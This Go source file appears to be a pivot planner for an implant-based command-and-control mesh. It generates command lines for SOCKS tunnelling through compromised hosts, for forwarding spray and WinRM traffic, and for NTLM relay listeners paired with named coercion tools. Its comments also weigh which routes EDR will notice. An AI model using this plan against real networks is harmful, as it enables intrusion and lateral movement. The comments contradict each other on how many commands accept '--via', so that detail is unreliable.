package raccroute

// RaccoonRoute — the pivot planner.
//
// WHAT IT IS FOR. This mesh already has every pivoting primitive it needs: `socks` builds a
// multi-hop circuit, nine commands take `--via` to forward a connection through peers, and
// `proxy` puts a MITM on a target's loopback. What it does not have is the step before all
// of that — deciding WHICH rascal can see the thing you want and what the resulting command
// line actually is. That decision is currently made in the operator's head, from a `recon`
// output scrolled past twenty minutes ago.
//
// THE DISTINCTION THIS PACKAGE EXISTS TO ENFORCE. There are two completely different kinds
// of pivot in this codebase, and conflating them is the mistake that produces commands that
// cannot work:
//
//  1. A PEER COMMAND runs ON a rascal. The pivot is choosing which rascal — nothing is
//     tunnelled, and the rascal's own host does the work. `recon`, `relayscan`, `ldap` and
//     friends are of this kind.
//  2. `--via` / `socks --chain` FORWARD A CONNECTION through peers. Here the forward peer
//     makes the real TCP connection, so its host and its EDR see the traffic. Only ten
//     commands accept `--via`, and emitting it on any other is a command that fails.
//
// WHAT IT REFUSES TO PRETEND. Reachability here is BELIEF, not knowledge: it is assembled
// from what peers reported about their own interfaces. A firewall between two hops, a
// host-based filter, NAC, or an EDR that kills the forward peer's socket are all invisible
// until something is actually attempted — which is why every hop carries its evidence level
// and why `Verify` exists as a separate, explicit act.

import (
	"fmt"
	"net"
	"sort"
	"strings"
)

// Evidence is how much the planner actually knows about a hop's reach.
type Evidence string

const (
	// Reported: the peer told us it has an interface or route covering the target. The
	// strongest thing available without touching anything — and still only a claim about
	// LAYER 3. A reported route says nothing about a firewall in the path.
	Reported Evidence = "reported"
	// Assumed: no peer reported a route to the target, so this is a guess based on nothing.
	// Shown as such, because an unlabelled guess is how an operator ends up explaining to a
	// client why a scan came from the wrong subnet.
	Assumed Evidence = "assumed"
	// Verified: a connection through this chain actually completed. Only Verify() sets it,
	// and only for the exact host:port that was tried.
	Verified Evidence = "verified"
)

// Peer is one rascal as the planner sees it: what it says it can reach.
type Peer struct {
	ID    string   `json:"id"`
	Label string   `json:"label"`
	OS    string   `json:"os"`
	Alive bool     `json:"alive"`
	Nets  []string `json:"nets"` // CIDRs the peer reported for its own interfaces
	// Facts is the same information with its PROVENANCE kept: what the mesh derived, what
	// the host's own routing table said, what the operator asserted. Nets stays the flat
	// list the planner computes with; Facts is what lets a surface say which answer to
	// doubt.
	Facts []RouteFact `json:"facts,omitempty"`
}

// Hop is one step of a route.
type Hop struct {
	PeerID   string   `json:"peer_id"`
	Label    string   `json:"label"`
	OS       string   `json:"os,omitempty"`
	Nets     []string `json:"nets,omitempty"`
	Evidence Evidence `json:"evidence"`
	// Note is why this hop is in the route, in the operator's terms.
	Note string `json:"note,omitempty"`
}

// Mode selects what the route is FOR. The commands differ completely, and so does who sees
// the traffic — which is the part worth choosing deliberately.
type Mode string

const (
	// ModeTunnel: an operator-side SOCKS circuit, so the operator's OWN tools reach the
	// target. The exit peer's host makes every connection.
	ModeTunnel Mode = "tunnel"
	// ModeOnPeer: run a peer command on the rascal that already has the route. Nothing is
	// tunnelled; this is the quietest option and the one most often forgotten.
	ModeOnPeer Mode = "on-peer"
	// ModeForward: run a command that supports `--via`, forwarding its connection through
	// the chain. Only for the nine commands that accept it.
	ModeForward Mode = "forward"
	// ModeRelay: position an NTLM/Kerberos relay. Its own mode because the question is not
	// "can I reach it" but "what may relay to what", which is a protocol-level matrix.
	ModeRelay Mode = "relay"
)

// Step is one command the operator is meant to run, with the reason it comes where it does.
type Step struct {
	// Where the command is typed: "operator" for a controller-local command, or the peer id
	// for something that runs on a rascal.
	Where string `json:"where"`
	Cmd   string `json:"cmd"`
	Why   string `json:"why"`
	// External marks a command this repo does NOT ship — the planner names the tool rather
	// than pretending there is a built-in for it.
	External bool `json:"external,omitempty"`
}

// Route is a plan: the chain, the commands, and what the plan cannot know.
type Route struct {
	Target string `json:"target"`
	Mode   Mode   `json:"mode"`
	Hops   []Hop  `json:"hops"`
	Steps  []Step `json:"steps"`
	// Gaps is what this plan does not and cannot establish. Part of the plan rather than a
	// footnote: the planner's output looks authoritative, and the gaps are what keep it
	// from being trusted as more than a plan.
	Gaps []string `json:"gaps"`
}

// viaCapable is the exact set of commands that accept `--via`. Hardcoded on purpose and
// guarded by a test against controller/cmdhelp.go: emitting `--via` on a command that does
// not take it produces a command line that fails, and the operator blames the pivot rather
// than the flag.
var viaCapable = []string{
	"bloodhound", "ldap", "netshare-search", "proxy", "recon",
	"smb", "spray", "vmloot", "winrm",
}

// ViaCapable reports whether a command accepts --via.
func ViaCapable(cmd string) bool {
	base := strings.Fields(strings.ToLower(strings.TrimSpace(cmd)))
	if len(base) == 0 {
		return false
	}
	for _, c := range viaCapable {
		if c == base[0] {
			return true
		}
	}
	return false
}

// ViaCapableCommands returns the list, for a help text that cannot drift from the code.
func ViaCapableCommands() []string {
	out := append([]string(nil), viaCapable...)
	sort.Strings(out)
	return out
}

// Plan builds a route to target through the available peers.
//
// target is host:port, a bare host, or a CIDR. chain is an optional operator-forced hop
// list (peer ids, in order); when empty the planner picks the exit itself from what the
// peers reported.
func Plan(target string, peers []Peer, mode Mode, chain []string, onPeerCmd string) (Route, error) {
	t := strings.TrimSpace(target)
	if t == "" {
		return Route{}, fmt.Errorf("raccroute: no target")
	}
	r := Route{Target: t, Mode: mode}

	host := t
	if h, _, err := net.SplitHostPort(t); err == nil {
		host = h
	}
	ip := net.ParseIP(host)
	if ip == nil {
		// A CIDR target is a scan target, not a connect target.
		if _, n, err := net.ParseCIDR(host); err == nil {
			ip = n.IP
		}
	}

	// Who claims to see it?
	var reported, alive []Peer
	for _, p := range peers {
		if !p.Alive {
			continue
		}
		alive = append(alive, p)
		if ip != nil && peerCovers(p, ip) {
			reported = append(reported, p)
		}
	}
	if len(alive) == 0 {
		return Route{}, fmt.Errorf("raccroute: no live peer to pivot through")
	}

	// Build the hop list.
	if len(chain) > 0 {
		for _, id := range chain {
			p, ok := findPeer(peers, id)
			if !ok {
				return Route{}, fmt.Errorf("raccroute: %q is not a known peer", id)
			}
			h := Hop{PeerID: p.ID, Label: p.Label, OS: p.OS, Nets: p.Nets, Evidence: Assumed,
				Note: "forced by the operator"}
			if ip != nil && peerCovers(p, ip) {
				h.Evidence, h.Note = Reported, "reports an interface covering the target"
			}
			r.Hops = append(r.Hops, h)
		}
	} else if len(reported) > 0 {
		p := reported[0]
		r.Hops = []Hop{{PeerID: p.ID, Label: p.Label, OS: p.OS, Nets: p.Nets,
			Evidence: Reported, Note: "reports an interface covering the target"}}
		if len(reported) > 1 {
			var others []string
			for _, o := range reported[1:] {
				others = append(others, shortID(o.ID))
			}
			r.Gaps = append(r.Gaps, "More than one peer reports a route to this target ("+
				strings.Join(others, ", ")+" as well). The planner picked the first; pick "+
				"deliberately — they are not equally quiet, and one of them may be the "+
				"target's own segment.")
		}
	} else {
		p := alive[0]
		r.Hops = []Hop{{PeerID: p.ID, Label: p.Label, OS: p.OS, Nets: p.Nets,
			Evidence: Assumed, Note: "NO peer reported a route to this target"}}
		r.Gaps = append(r.Gaps, "No peer reported an interface covering "+host+
			", so this exit is a GUESS. Run `recon` on a candidate first, or verify the hop "+
			"before building anything on top of it.")
	}

	exit := r.Hops[len(r.Hops)-1]
	chainIDs := make([]string, 0, len(r.Hops))
	for _, h := range r.Hops {
		chainIDs = append(chainIDs, h.PeerID)
	}

	switch mode {
	case ModeTunnel:
		cmd := "socks start " + exit.PeerID
		if len(chainIDs) > 1 {
			cmd += " --chain " + strings.Join(chainIDs, ",")
		}
		r.Steps = append(r.Steps,
			Step{Where: "operator", Cmd: cmd,
				Why: "Opens a SOCKS5 listener on the operator host (default 127.0.0.1:1080) whose " +
					"egress is " + shortID(exit.PeerID) + ". Everything the operator's own tools do " +
					"then leaves from THAT host — which is the point and the cost."},
			Step{Where: "operator", Cmd: "<your tool> --proxy socks5://127.0.0.1:1080 " + t,
				External: true,
				Why: "Point the tool at the local listener. The target sees the EXIT PEER's address, " +
					"and the exit peer's host sees a connection it never made on its own."},
			Step{Where: "operator", Cmd: "socks stop",
				Why: "Close it when done. A forgotten SOCKS listener is an open door on the " +
					"operator host and a live circuit through someone else's machine."})
		r.Gaps = append(r.Gaps,
			"The forward peer's host makes the real connection, so its EDR sees it — a documented "+
				"trade-off of every --via/socks path, not a bug.")
	case ModeOnPeer:
		cmd := strings.TrimSpace(onPeerCmd)
		if cmd == "" {
			cmd = "recon"
		}
		r.Steps = append(r.Steps,
			Step{Where: exit.PeerID, Cmd: "use " + shortID(exit.PeerID),
				Why: "Select the rascal that already has the route. Nothing is tunnelled in this " +
					"mode, which makes it the quietest option available — and the one most often " +
					"skipped in favour of a tunnel nobody needed."},
			Step{Where: exit.PeerID, Cmd: cmd,
				Why: "Runs ON that host, from its own address. The traffic is indistinguishable " +
					"from that host doing it, because that host IS doing it."})
	case ModeForward:
		cmd := strings.TrimSpace(onPeerCmd)
		if cmd == "" {
			return Route{}, fmt.Errorf("raccroute: forward mode needs the command to forward "+
				"(one of: %s). Without one there is nothing to put --via on — use on-peer mode "+
				"to run a command on the rascal instead", strings.Join(ViaCapableCommands(), ", "))
		}
		if !ViaCapable(cmd) {
			return Route{}, fmt.Errorf("raccroute: %q does not accept --via. Commands that do: %s. "+
				"Use on-peer mode instead (run it on the rascal that has the route)",
				strings.Fields(cmd)[0], strings.Join(ViaCapableCommands(), ", "))
		}
		r.Steps = append(r.Steps,
			Step{Where: "operator", Cmd: cmd + " --via " + strings.Join(chainIDs, ","),
				Why: "The LAST peer in the chain makes the real connection to " + t + "; the " +
					"earlier ones only forward bytes. The command itself still executes where you " +
					"ran it."})
		r.Gaps = append(r.Gaps,
			"--via moves the CONNECTION, not the command. If the tool also needs to read a file or "+
				"a token from the target's host, forwarding the socket does not help.")
	case ModeRelay:
		listenOn := "<this peer's address in the victim's segment>"
		if len(exit.Nets) > 0 {
			listenOn = firstHostHint(exit.Nets[0])
		}
		r.Steps = append(r.Steps,
			Step{Where: exit.PeerID, Cmd: "use " + shortID(exit.PeerID),
				Why: "The rogue capture front-end has to be REACHABLE BY THE VICTIM, so it has to " +
					"listen inside the victim's segment — which means it runs on the rascal that is " +
					"in it. This is not a tunnelling problem, and --via does not solve it."},
			Step{Where: exit.PeerID, Cmd: "relayscan " + t + " --format targets",
				Why: "Find out what is even relayable from that vantage first: a target that " +
					"REQUIRES SMB signing cannot be relayed to over SMB, and learning that before " +
					"you coerce anything saves the one shot you get."},
			Step{Where: exit.PeerID, Cmd: "relay capture start --listen " + listenOn + ":445 --target <url>",
				Why: "The receiving half, in memory on that host. --target is the protocol you are " +
					"relaying TO, and which pairs are even possible is a matrix question, not a " +
					"routing one — read it before choosing."},
			Step{Where: "operator", Cmd: "<coercion tool> " + listenOn + " <victim>", External: true,
				Why: "COERCION IS NOT IN THIS REPO (pkg/command/relay.go states it explicitly). " +
					"PetitPotam / PrinterBug / DFSCoerce / ShadowCoerce / WebDAV coercion are " +
					"separate tools, and the planner names them rather than implying a built-in."},
			Step{Where: exit.PeerID, Cmd: "relay list",
				Why: "What actually authenticated, and whether a session is reusable. `relay socks " +
					"start` then hijacks a captured session instead of spending another coercion."})
		r.Gaps = append(r.Gaps,
			"Which source protocol may relay to which target protocol is NOT a routing question — "+
				"see the relay matrix: SMB-sourced NTLM carries signing flags that LDAP and ADCS "+
				"enforce, so the classic SMB→LDAP path is dead on a patched estate.",
			"Relay needs the victim to authenticate to YOU. Reachability in the other direction "+
				"(you → target) is necessary but not sufficient.")
	default:
		return Route{}, fmt.Errorf("raccroute: unknown mode %q", mode)
	}

	// Gaps that apply to every plan, because they are properties of planning from reports.
	r.Gaps = append(r.Gaps,
		"Every hop here is layer-3 BELIEF assembled from what peers reported about their own "+
			"interfaces. A firewall, a host-based filter or NAC between two hops is invisible "+
			"until something is attempted.",
		"A peer that is alive is not a peer that is permitted: scope is enforced per command, "+
			"not by this plan.")
	return r, nil
}

// firstHostHint turns a reported CIDR into something an operator can read as "listen here",
// without pretending to know the peer's actual address in that network — the planner has the
// network, not the interface address.
func firstHostHint(cidr string) string {
	if _, n, err := net.ParseCIDR(strings.TrimSpace(cidr)); err == nil {
		return "<this peer's " + n.String() + " address>"
	}
	return "<this peer's address in the victim's segment>"
}

func peerCovers(p Peer, ip net.IP) bool {
	for _, c := range p.Nets {
		c = strings.TrimSpace(c)
		if c == "" {
			continue
		}
		if _, n, err := net.ParseCIDR(c); err == nil && n.Contains(ip) {
			return true
		}
		// A bare address counts as a /32 or /128.
		if a := net.ParseIP(c); a != nil && a.Equal(ip) {
			return true
		}
	}
	return false
}

func findPeer(peers []Peer, id string) (Peer, bool) {
	id = strings.TrimSpace(id)
	for _, p := range peers {
		if p.ID == id || strings.HasPrefix(p.ID, id) {
			return p, true
		}
	}
	return Peer{}, false
}

func shortID(id string) string {
	if len(id) > 12 {
		return id[:12]
	}
	return id
}

// RestGaps is the package-level honesty list, printed by the command and the card.
func RestGaps() []string {
	return []string{
		"This is a PLANNER. It reads what peers reported and emits commands; it does not " +
			"establish a route, and nothing it prints has been tried unless you verified it.",
		"Reachability is layer 3 only. A reported route means the peer has an interface in " +
			"that network — not that a firewall, a NAC posture check or a host-based filter " +
			"will let a connection through.",
		"The two kinds of pivot are not interchangeable: a peer command runs ON a rascal " +
			"(nothing tunnelled, quietest), while --via and socks forward a CONNECTION so the " +
			"forward peer's host and EDR see traffic it never initiated.",
		"Only nine commands accept --via. The planner refuses to emit it on any other, because " +
			"the resulting command line would fail and the pivot would be blamed.",
		"Coercion is not implemented here. The relay mode names PetitPotam / PrinterBug / " +
			"DFSCoerce / ShadowCoerce as external tools, which is what they are for this repo.",
		"There is no firewall mode. In this mesh the implant dials OUT, so no inbound rule is " +
			"needed on a pivot — the hole that a classic ssh/chisel pivot has to punch does not " +
			"exist here, and inventing a mode for it would teach the wrong model.",
	}
}
